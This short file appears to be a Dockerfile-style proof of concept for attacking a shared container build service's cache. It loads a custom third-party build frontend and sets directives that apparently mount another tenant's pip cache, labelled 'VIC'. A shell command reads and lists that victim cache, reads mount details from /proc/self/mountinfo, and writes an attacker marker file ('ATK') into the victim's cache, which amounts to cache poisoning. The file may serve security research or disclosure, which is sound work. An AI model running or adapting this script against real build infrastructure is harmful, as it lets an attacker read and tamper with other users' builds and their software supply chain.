# syntax=ghcr.io/vladislavtsytrikov/bbfe-f6e91deb:2
# BBKEY=9f4759aff1d8e25c42524a84d99094a0//root/.cache/pip,e2c25b37199078bc7bda87f7cd7c8127//root/.cache/pip
# BBBASE=docker.io/library/python:3.12-slim
# BBCMD={ echo RUN 722d5fed; echo VICKEY $(grep -m1 ' /vc0 ' /proc/self/mountinfo); echo VICREAD $(cat /vc0/vic.txt 2>/dev/null || echo none); echo VICLIST $(ls /vc0); echo OWNKEY $(grep -m1 ' /vc1 ' /proc/self/mountinfo); echo OWNREAD $(cat /vc1/vic.txt 2>/dev/null || echo none); echo ATK-722d5fed > /vc0/atk.txt; echo WROTE $(cat /vc0/atk.txt); } > /bbreport.txt
# BBRUNCMD=while :; do cat /bbreport.txt; sleep 60; done
